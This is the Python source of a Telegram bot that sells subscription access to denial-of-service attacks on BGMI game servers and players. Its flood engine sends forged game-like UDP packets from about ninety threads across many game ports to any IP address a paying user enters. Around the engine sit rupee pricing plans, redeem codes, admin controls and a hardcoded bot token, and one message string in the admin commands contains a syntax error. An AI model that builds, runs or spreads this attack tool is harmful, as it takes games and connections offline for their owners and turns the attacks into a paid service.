import os
import sys
import time
import json
import random
import struct
import socket
import threading
import sqlite3
import asyncio
import logging
from datetime import datetime, timedelta
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes, MessageHandler, filters

# ========== CONFIG ==========
BOT_TOKEN = "8987736558:AAE0ZRGfkTfQQzlivSv9Mri-1YpBz6HgNEQ"
ADMIN_ID = 7420837327
ADMIN_USERNAME = "@ayan_vip_admin"
COOLDOWN_SECONDS = 60
MAX_DURATION = 300  # Max 300 seconds for all plans

# ========== BGMI UDP PORTS ==========
BGMI_PORTS = []
# Main port ranges
for port in range(7000, 8000): BGMI_PORTS.append(port)
for port in range(10000, 10100): BGMI_PORTS.append(port)
for port in range(20000, 20100): BGMI_PORTS.append(port)
for port in range(24000, 24100): BGMI_PORTS.append(port)
for port in range(30000, 30300): BGMI_PORTS.append(port)
for port in range(41000, 41200): BGMI_PORTS.append(port)
# Specific known ports
specific_ports = [8011, 9030, 10491, 10612, 11455, 12235, 13748, 13894, 13972, 17000, 17500]
for p in specific_ports: BGMI_PORTS.append(p)
# Remove duplicates
BGMI_PORTS = list(set(BGMI_PORTS))

# ========== DATABASE ==========
DB_PATH = "users.db"

def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (user_id INTEGER PRIMARY KEY,
                  plan TEXT DEFAULT 'none',
                  expiry TEXT,
                  attacks INTEGER DEFAULT 0,
                  last_attack REAL DEFAULT 0,
                  is_admin INTEGER DEFAULT 0)''')
    # Set admin
    c.execute("INSERT OR IGNORE INTO users (user_id, plan, expiry, is_admin) VALUES (?, 'lifetime', ?, 1)",
              (ADMIN_ID, (datetime.now() + timedelta(days=36500)).isoformat()))
    conn.commit()
    conn.close()

def get_user(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
    user = c.fetchone()
    if not user:
        c.execute("INSERT INTO users (user_id, plan, expiry, is_admin) VALUES (?, 'none', 'none', 0)",
                  (user_id,))
        conn.commit()
        c.execute("SELECT * FROM users WHERE user_id = ?", (user_id,))
        user = c.fetchone()
    conn.close()
    return {"user_id": user[0], "plan": user[1], "expiry": user[2],
            "attacks": user[3], "last_attack": user[4], "is_admin": user[5]}

def update_user(user_id, **kwargs):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    for k, v in kwargs.items():
        c.execute(f"UPDATE users SET {k} = ? WHERE user_id = ?", (v, user_id))
    conn.commit()
    conn.close()

def get_all_users():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT user_id, plan, expiry, attacks FROM users WHERE is_admin = 0")
    users = c.fetchall()
    conn.close()
    return users

# ========== ATTACK STATE ==========
active_attacks = {}
stop_events = {}

# ========== FLOOD ENGINE ==========
class BGMIUDPFlood:
    def __init__(self, target_ip, target_port, duration):
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = duration
        self.sent_packets = 0
        self.start_time = 0

    def create_payload(self, size=128):
        """Create realistic BGMI game packet"""
        cmd = random.randint(0, 255)
        seq = random.randint(0, 65535)
        ts = int(time.time() * 1000) & 0xFFFFFFFF
        player_id = random.randint(1000000, 9999999)
        session = random.getrandbits(64).to_bytes(8, 'big')
        payload = struct.pack('!BHI', cmd, seq, ts)
        payload += struct.pack('!I', player_id)
        payload += session
        payload += os.urandom(max(0, size - len(payload) - 4))
        payload += struct.pack('!I', random.randint(0, 0xFFFFFFFF))
        return payload

    def worker(self, port, stop_event):
        """Single thread worker for one port"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.settimeout(0.5)

            while not stop_event.is_set():
                payload = self.create_payload(random.randint(64, 256))
                try:
                    sock.sendto(payload, (self.target_ip, port))
                    self.sent_packets += 1
                except:
                    pass

                # Smart delay - keeps user internet normal
                delay = random.uniform(0.002, 0.010)
                time.sleep(delay)

                # Every 50 packets, longer pause
                if self.sent_packets % 50 == 0:
                    time.sleep(0.05)

        except:
            pass
        finally:
            try: sock.close()
            except: pass

    def start(self, stop_event):
        """Start multi-port flood attack"""
        self.start_time = time.monotonic()
        threads = []

        # Select top 30 ports for maximum impact
        attack_ports = BGMI_PORTS[:30]

        # 3 threads per port = 90 threads total
        for port in attack_ports:
            for _ in range(3):
                t = threading.Thread(target=self.worker, args=(port, stop_event), daemon=True)
                t.start()
                threads.append(t)

        # Also flood the specific port from HTTP Canary with more threads
        if self.target_port not in attack_ports:
            for _ in range(10):
                t = threading.Thread(target=self.worker, args=(self.target_port, stop_event), daemon=True)
                t.start()
                threads.append(t)

        return threads

# ========== TELEGRAM BOT ==========
application = None

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user(user_id)

    if user['is_admin']:
        msg = (
            f"👑 *ADMIN PANEL v9.0* 👑\n\n"
            f"ID: `{user_id}`\n"
            f"Plan: *LIFETIME (ADMIN)*\n\n"
            f"*USER COMMANDS:*\n"
            f"`/attack <ip:port> <seconds>` - Start attack\n"
            f"`/stop` - Stop attack\n"
            f"`/myplan` - Check your plan\n"
            f"`/plans` - View plans & pricing\n"
            f"`/redeem <code>` - Activate plan\n\n"
            f"*ADMIN COMMANDS:*\n"
            f"`/add <user_id> <days>` - Add plan to user\n"
            f"`/remove <user_id>` - Remove user plan\n"
            f"`/users` - List all users\n"
            f"`/broadcast <msg>` - Message all users\n"
            f"`/stats` - Bot statistics\n"
            f"`/stopall` - Stop all attacks"
        )
    else:
        plan_status = f"*{user['plan'].upper()}*" if user['plan'] != 'none' else "*NO PLAN*"
        expiry_text = f"Expires: `{user['expiry'][:10]}`" if user['expiry'] and user['expiry'] != 'none' else "No plan active"

        msg = (
            f"⚔️ *BGMI ATTACK BOT v9.0* ⚔️\n\n"
            f"👤 User: `{user_id}`\n"
            f"📋 Plan: {plan_status}\n"
            f"⏳ {expiry_text}\n"
            f"📊 Attacks: `{user['attacks']}`\n\n"
            f"*COMMANDS:*\n"
            f"`/attack <ip:port> <seconds>` - Start attack\n"
            f"`/stop` - Stop current attack\n"
            f"`/myplan` - Check your plan\n"
            f"`/plans` - Buy a plan\n"
            f"`/redeem <code>` - Activate plan code\n\n"
            f"📱 Contact: {ADMIN_USERNAME}"
        )
    await update.message.reply_text(msg, parse_mode='Markdown')

async def attack_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user(user_id)

    # Check if user has a plan
    if user['plan'] == 'none':
        await update.message.reply_text(
            f"❌ *No active plan!*\n\nYou need to buy a plan first.\nUse /plans to see options.\nContact: {ADMIN_USERNAME}",
            parse_mode='Markdown'
        )
        return

    # Check expiry
    if user['expiry'] and user['expiry'] != 'none':
        try:
            expiry = datetime.fromisoformat(user['expiry'])
            if datetime.now() > expiry:
                update_user(user_id, plan='none', expiry='none')
                await update.message.reply_text(
                    f"❌ *Plan expired!*\nContact {ADMIN_USERNAME} to renew.",
                    parse_mode='Markdown'
                )
                return
        except:
            pass

    # Parse arguments
    if len(context.args) < 2:
        await update.message.reply_text(
            "❌ *Usage:* `/attack <ip:port> <seconds>`\n"
            "Example: `/attack 192.168.1.1:20010 120`\n\n"
            "Max duration: 300 seconds",
            parse_mode='Markdown'
        )
        return

    try:
        target = context.args[0]
        duration = int(context.args[1])

        # Parse IP:Port
        if ':' in target:
            ip, port_str = target.split(':')
            port = int(port_str)
        else:
            ip = target
            port = 20010

        # Validate IP
        socket.inet_aton(ip)

        # Validate duration
        if duration < 10:
            await update.message.reply_text("❌ Minimum duration: 10 seconds", parse_mode='Markdown')
            return
        if duration > MAX_DURATION:
            await update.message.reply_text(f"❌ Maximum duration: {MAX_DURATION} seconds", parse_mode='Markdown')
            return

        # Check if attack already running
        if user_id in active_attacks and active_attacks[user_id] is not None:
            await update.message.reply_text("⚠️ *Attack already running!*\nUse /stop first.", parse_mode='Markdown')
            return

        # Check cooldown (except admin)
        if not user['is_admin']:
            cooldown_left = COOLDOWN_SECONDS - (time.time() - user['last_attack'])
            if cooldown_left > 0:
                await update.message.reply_text(
                    f"⏳ *Cooldown:* {int(cooldown_left)}s remaining\nWait before next attack.",
                    parse_mode='Markdown'
                )
                return

        # Create stop event
        stop_event = threading.Event()
        stop_events[user_id] = stop_event

        # Start flood
        flooder = BGMIUDPFlood(ip, port, duration)
        flooder.start(stop_event)

        active_attacks[user_id] = {
            'flooder': flooder,
            'ip': ip,
            'port': port,
            'duration': duration,
            'start_time': time.monotonic(),
            'user_id': user_id
        }

        # Update stats
        update_user(user_id, attacks=user['attacks'] + 1, last_attack=time.time())

        await update.message.reply_text(
            f"🔥 *ATTACK LAUNCHED!* 🔥\n\n"
            f"🎯 Target: `{ip}:{port}`\n"
            f"⏱ Duration: `{duration}s`\n"
            f"📡 Method: `BGMI Multi-Port UDP Flood`\n"
            f"🔢 Ports: `{len(BGMI_PORTS)}`\n"
            f"👤 User: `{user_id}`\n\n"
            f"Use /stop to halt early.\n"
            f"⏳ Attack will auto-stop after {duration}s",
            parse_mode='Markdown'
        )

        # Monitor attack with precise timing
        async def monitor_attack():
            start = time.monotonic()
            last_report = 0
            while not stop_event.is_set():
                elapsed = time.monotonic() - start
                remaining = duration - elapsed

                if remaining <= 0:
                    stop_event.set()
                    active_attacks[user_id] = None
                    await update.message.reply_text(
                        f"✅ *ATTACK COMPLETE!* ✅\n\n"
                        f"🎯 `{ip}:{port}`\n"
                        f"⏱ Duration: `{duration}s`\n"
                        f"📦 Packets sent: `{flooder.sent_packets}`\n"
                        f"📊 ~{flooder.sent_packets//max(duration,1)} packets/sec\n\n"
                        f"⏳ Cooldown: 60s",
                        parse_mode='Markdown'
                    )
                    break

                # Report every 30 seconds
                if int(elapsed) // 30 > last_report:
                    last_report = int(elapsed) // 30
                    try:
                        await update.message.reply_text(
                            f"📊 *Attack Progress:*\n"
                            f"⏱ `{int(elapsed)}s / {duration}s`\n"
                            f"📦 Packets: `{flooder.sent_packets}`\n"
                            f"⏳ Remaining: `{int(remaining)}s`",
                            parse_mode='Markdown'
                        )
                    except:
                        pass

                await asyncio.sleep(1)

        asyncio.create_task(monitor_attack())

    except ValueError:
        await update.message.reply_text("❌ Invalid port or duration. Use numbers only.", parse_mode='Markdown')
    except socket.error:
        await update.message.reply_text("❌ Invalid IP address format.", parse_mode='Markdown')
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}", parse_mode='Markdown')

async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user(user_id)

    # Admin can stop any attack
    if user['is_admin']:
        # Check if user specified a target
        if context.args:
            try:
                target_id = int(context.args[0])
                if target_id in stop_events and stop_events[target_id]:
                    stop_events[target_id].set()
                    active_attacks[target_id] = None
                    await update.message.reply_text(f"🛑 Stopped attack for user `{target_id}`", parse_mode='Markdown')
                    return
            except:
                pass

    if user_id in stop_events and stop_events[user_id]:
        stop_events[user_id].set()
        active_attacks[user_id] = None
        await update.message.reply_text("🛑 *Attack stopped!*", parse_mode='Markdown')
    else:
        await update.message.reply_text("❌ No active attack running.", parse_mode='Markdown')

async def myplan_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user(user_id)

    if user['plan'] == 'none':
        msg = (
            f"❌ *No Active Plan*\n\n"
            f"👤 ID: `{user_id}`\n"
            f"📋 Plan: *NONE*\n\n"
            f"Use /plans to see available plans.\n"
            f"Contact: {ADMIN_USERNAME}"
        )
    else:
        expiry_display = user['expiry'][:10] if user['expiry'] and user['expiry'] != 'none' else 'Lifetime'
        msg = (
            f"📋 *Your Plan Details*\n\n"
            f"👤 ID: `{user_id}`\n"
            f"📋 Plan: *{user['plan'].upper()}*\n"
            f"⏳ Expiry: `{expiry_display}`\n"
            f"📊 Attacks Done: `{user['attacks']}`\n"
            f"⏱ Max Duration: `{MAX_DURATION}s`\n"
            f"⏳ Cooldown: `{COOLDOWN_SECONDS}s`"
        )
    await update.message.reply_text(msg, parse_mode='Markdown')

async def plans_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("📅 7 Days - ₹199", callback_data="plan_7")],
        [InlineKeyboardButton("📅 15 Days - ₹349", callback_data="plan_15")],
        [InlineKeyboardButton("📅 30 Days - ₹599", callback_data="plan_30")],
        [InlineKeyboardButton("📅 60 Days - ₹999", callback_data="plan_60")],
        [InlineKeyboardButton("👑 365 Days - ₹2499", callback_data="plan_365")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    await update.message.reply_text(
        f"💰 *AVAILABLE PLANS*\n\n"
        f"📅 7 Days — ₹199\n"
        f"📅 15 Days — ₹349\n"
        f"📅 30 Days — ₹599\n"
        f"📅 60 Days — ₹999\n"
        f"👑 365 Days — ₹2499\n\n"
        f"⚡ *All plans include:*\n"
        f"✅ Max {MAX_DURATION}s attack duration\n"
        f"✅ Multi-port UDP flood\n"
        f"✅ No internet slowdown\n"
        f"✅ 24/7 bot uptime\n\n"
        f"📱 *Payment:* UPI to `bgmi@upi`\n"
        f"Send screenshot to {ADMIN_USERNAME}\n"
        f"After payment, admin will give you code.\n"
        f"Use `/redeem CODE` to activate.\n\n"
        f"👇 *Select a plan:*",
        parse_mode='Markdown',
        reply_markup=reply_markup
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    data = query.data
    if data.startswith("plan_"):
        days = data.replace("plan_", "")
        prices = {"7": "₹199", "15": "₹349", "30": "₹599", "60": "₹999", "365": "₹2499"}

        await query.edit_message_text(
            f"📌 *Plan: {days} Days*\n"
            f"💵 Price: {prices.get(days, 'N/A')}\n\n"
            f"📱 Pay via UPI: `bgmi@upi`\n"
            f"Send payment screenshot to {ADMIN_USERNAME}\n\n"
            f"After payment, admin will give you a code.\n"
            f"Use: `/redeem YOUR_CODE`",
            parse_mode='Markdown'
        )

async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user(user_id)

    if not context.args:
        await update.message.reply_text("❌ Usage: `/redeem <code>`", parse_mode='Markdown')
        return

    code = context.args[0].strip().upper()

    # Check if code exists in database
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT * FROM codes WHERE code = ? AND used = 0", (code,))
    code_data = c.fetchone()
    conn.close()

    if code_data:
        code_id, code_str, days, used = code_data
        expiry = (datetime.now() + timedelta(days=days)).isoformat()

        # Determine plan name based on days
        if days <= 7:
            plan_name = "7days"
        elif days <= 15:
            plan_name = "15days"
        elif days <= 30:
            plan_name = "30days"
        elif days <= 60:
            plan_name = "60days"
        else:
            plan_name = "365days"

        update_user(user_id, plan=plan_name, expiry=expiry)

        # Mark code as used
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("UPDATE codes SET used = 1, used_by = ?, used_at = ? WHERE code = ?",
                  (user_id, datetime.now().isoformat(), code))
        conn.commit()
        conn.close()

        await update.message.reply_text(
            f"✅ *PLAN ACTIVATED!* ✅\n\n"
            f"📋 Plan: *{plan_name.upper()}*\n"
            f"⏳ Expires: `{expiry[:10]}`\n"
            f"⚡ Max Duration: `{MAX_DURATION}s`\n\n"
            f"Use `/attack <ip:port> <seconds>` to start!",
            parse_mode='Markdown'
        )
    else:
        await update.message.reply_text(
            f"❌ *Invalid or used code!*\nContact {ADMIN_USERNAME} for a valid code.",
            parse_mode='Markdown'
        )

# ========== ADMIN COMMANDS ==========

async def admin_add(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!* Only admin can use this.", parse_mode='Markdown')
        return

    if len(context.args) < 2:
        await update.message.reply_text(
            "❌ *Usage:* `/add <user_id> <days>`\n"
            "Example: `/add 123456789 30`\n\n"
            "Days options: 7, 15, 30, 60, 365",
            parse_mode='Markdown'
        )
        return

    try:
        target_id = int(context.args[0])
        days = int(context.args[1])

        if days <= 0:
            await update.message.reply_text("❌ Days must be positive.", parse_mode='Markdown')
            return

        # Determine plan name
        if days <= 7:
            plan_name = "7days"
        elif days <= 15:
            plan_name = "15days"
        elif days <= 30:
            plan_name = "30days"
        elif days <= 60:
            plan_name = "60days"
        else:
            plan_name = "365days"

        expiry = (datetime.now() + timedelta(days=days)).isoformat()
        update_user(target_id, plan=plan_name, expiry=expiry)

        await update.message.reply_text(
            f"✅ *Plan Added!* ✅\n\n"
            f"👤 User: `{target_id}`\n"
            f"📋 Plan: *{plan_name.upper()}*\n"
            f"⏳ Duration: `{days} days`\n"
            f"📅 Expires: `{expiry[:10]}`",
            parse_mode='Markdown'
        )

        # Try to notify user
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text=f"✅ *Plan Activated by Admin!* ✅\n\n"
                     f"📋 Plan: *{plan_name.upper()}*\n"
                     f"⏳ Duration: `{days} days`\n"
                     f"📅 Expires: `{expiry[:10]`\n\n"
                     f"Use `/attack <ip:port> <seconds>` to start!",
                parse_mode='Markdown'
            )
        except:
            pass

    except ValueError:
        await update.message.reply_text("❌ Invalid user_id or days. Use numbers only.", parse_mode='Markdown')
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}", parse_mode='Markdown')

async def admin_remove(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    if not context.args:
        await update.message.reply_text("❌ Usage: `/remove <user_id>`", parse_mode='Markdown')
        return

    try:
        target_id = int(context.args[0])
        update_user(target_id, plan='none', expiry='none')

        # Stop any active attack
        if target_id in stop_events and stop_events[target_id]:
            stop_events[target_id].set()
            active_attacks[target_id] = None

        await update.message.reply_text(f"✅ Removed plan for user `{target_id}`", parse_mode='Markdown')
    except:
        await update.message.reply_text("❌ Invalid user ID.", parse_mode='Markdown')

async def admin_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    users = get_all_users()
    if not users:
        await update.message.reply_text("📊 No users found.", parse_mode='Markdown')
        return

    msg = f"📊 *ALL USERS ({len(users)})*\n\n"
    for uid, plan, expiry, attacks in users:
        plan_display = plan if plan != 'none' else '❌ No Plan'
        expiry_display = expiry[:10] if expiry and expiry != 'none' else 'N/A'
        msg += f"👤 `{uid}` | *{plan_display}* | Exp: `{expiry_display}` | Attacks: `{attacks}`\n"

    # Split if too long
    if len(msg) > 4000:
        chunks = [msg[i:i+4000] for i in range(0, len(msg), 4000)]
        for chunk in chunks:
            await update.message.reply_text(chunk, parse_mode='Markdown')
    else:
        await update.message.reply_text(msg, parse_mode='Markdown')

async def admin_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    if not context.args:
        await update.message.reply_text("❌ Usage: `/broadcast <message>`", parse_mode='Markdown')
        return

    message = ' '.join(context.args)
    users = get_all_users()

    sent = 0
    failed = 0
    for uid, _, _, _ in users:
        try:
            await context.bot.send_message(
                chat_id=uid,
                text=f"📢 *BROADCAST FROM ADMIN*\n\n{message}",
                parse_mode='Markdown'
            )
            sent += 1
        except:
            failed += 1

    await update.message.reply_text(
        f"📢 *Broadcast Complete*\n\n"
        f"✅ Sent: `{sent}`\n"
        f"❌ Failed: `{failed}`\n"
        f"👥 Total: `{len(users)}`",
        parse_mode='Markdown'
    )

async def admin_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()

    c.execute("SELECT COUNT(*) FROM users")
    total_users = c.fetchone()[0]

    c.execute("SELECT COUNT(*) FROM users WHERE plan != 'none' AND is_admin = 0")
    active_users = c.fetchone()[0]

    c.execute("SELECT plan, COUNT(*) FROM users WHERE is_admin = 0 GROUP BY plan")
    plan_stats = c.fetchall()

    c.execute("SELECT SUM(attacks) FROM users")
    total_attacks = c.fetchone()[0] or 0

    c.execute("SELECT COUNT(*) FROM users WHERE is_admin = 0 AND plan = 'none'")
    no_plan = c.fetchone()[0]

    conn.close()

    msg = (
        f"📊 *BOT STATISTICS*\n\n"
        f"👥 Total Users: `{total_users}`\n"
        f"✅ Active Plans: `{active_users}`\n"
        f"❌ No Plan: `{no_plan}`\n"
        f"📦 Total Attacks: `{total_attacks}`\n\n"
        f"*Plan Distribution:*\n"
    )

    for plan, count in plan_stats:
        msg += f"• *{plan.upper()}*: `{count}`\n"

    msg += f"\n⚡ Max Duration: `{MAX_DURATION}s`\n"
    msg += f"⏳ Cooldown: `{COOLDOWN_SECONDS}s`\n"
    msg += f"🔢 BGMI Ports: `{len(BGMI_PORTS)}`"

    await update.message.reply_text(msg, parse_mode='Markdown')

async def admin_stopall(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    count = 0
    for uid, event in stop_events.items():
        if event:
            event.set()
            active_attacks[uid] = None
            count += 1

    await update.message.reply_text(f"🛑 Stopped `{count}` active attacks.", parse_mode='Markdown')

async def admin_gencode(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        await update.message.reply_text("❌ *Unauthorized!*", parse_mode='Markdown')
        return

    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: `/gencode <days>`\nExample: `/gencode 30`", parse_mode='Markdown')
        return

    try:
        days = int(context.args[0])
        if days <= 0:
            await update.message.reply_text("❌ Days must be positive.", parse_mode='Markdown')
            return

        # Generate unique code
        import hashlib
        code_str = f"BGMI{days}{random.randint(1000,9999)}{int(time.time())}"
        code = hashlib.md5(code_str.encode()).hexdigest()[:12].upper()

        # Save to database
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS codes
                     (id INTEGER PRIMARY KEY AUTOINCREMENT,
                      code TEXT UNIQUE,
                      days INTEGER,
                      used INTEGER DEFAULT 0,
                      used_by INTEGER DEFAULT 0,
                      used_at TEXT)''')
        c.execute("INSERT INTO codes (code, days) VALUES (?, ?)", (code, days))
        conn.commit()
        conn.close()

        await update.message.reply_text(
            f"✅ *Code Generated!* ✅\n\n"
            f"📌 Code: `{code}`\n"
            f"⏳ Days: `{days}`\n\n"
            f"User will use: `/redeem {code}`",
            parse_mode='Markdown'
        )
    except ValueError:
        await update.message.reply_text("❌ Invalid days. Use number only.", parse_mode='Markdown')

# ========== FLASK HEALTH CHECK ==========
flask_app = Flask(__name__)

@flask_app.route('/')
def health():
    return "BGMI BOT v9.0 - RUNNING ✅"

@flask_app.route('/stats')
def stats_route():
    return json.dumps({
        "status": "running",
        "active_attacks": len([k for k, v in active_attacks.items() if v is not None]),
        "bgmi_ports": len(BGMI_PORTS),
        "max_duration": MAX_DURATION,
        "cooldown": COOLDOWN_SECONDS
    })

def run_flask():
    flask_app.run(host='0.0.0.0', port=8080, debug=False, use_reloader=False)

# ========== MAIN ==========
def main():
    # Initialize database
    init_db()

    # Create codes table
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS codes
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  code TEXT UNIQUE,
                  days INTEGER,
                  used INTEGER DEFAULT 0,
                  used_by INTEGER DEFAULT 0,
                  used_at TEXT)''')
    conn.commit()
    conn.close()

    # Start Flask in background
    threading.Thread(target=run_flask, daemon=True).start()

    # Start bot
    global application
    app = Application.builder().token(BOT_TOKEN).build()

    # User commands
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("attack", attack_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("myplan", myplan_cmd))
    app.add_handler(CommandHandler("plans", plans_cmd))
    app.add_handler(CommandHandler("redeem", redeem_cmd))

    # Admin commands
    app.add_handler(CommandHandler("add", admin_add))
    app.add_handler(CommandHandler("remove", admin_remove))
    app.add_handler(CommandHandler("users", admin_users))
    app.add_handler(CommandHandler("broadcast", admin_broadcast))
    app.add_handler(CommandHandler("stats", admin_stats))
    app.add_handler(CommandHandler("stopall", admin_stopall))
    app.add_handler(CommandHandler("gencode", admin_gencode))

    # Callback handler
    app.add_handler(CallbackQueryHandler(button_handler))

    print("🤖 BGMI BOT v9.0 STARTED!")
    print(f"👑 Admin: {ADMIN_ID}")
    print(f"⚡ Max Duration: {MAX_DURATION}s")
    print(f"⏳ Cooldown: {COOLDOWN_SECONDS}s")
    print(f"🔢 BGMI Ports: {len(BGMI_PORTS)}")
    print(f"🌐 Health: http://0.0.0.0:8080")

    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()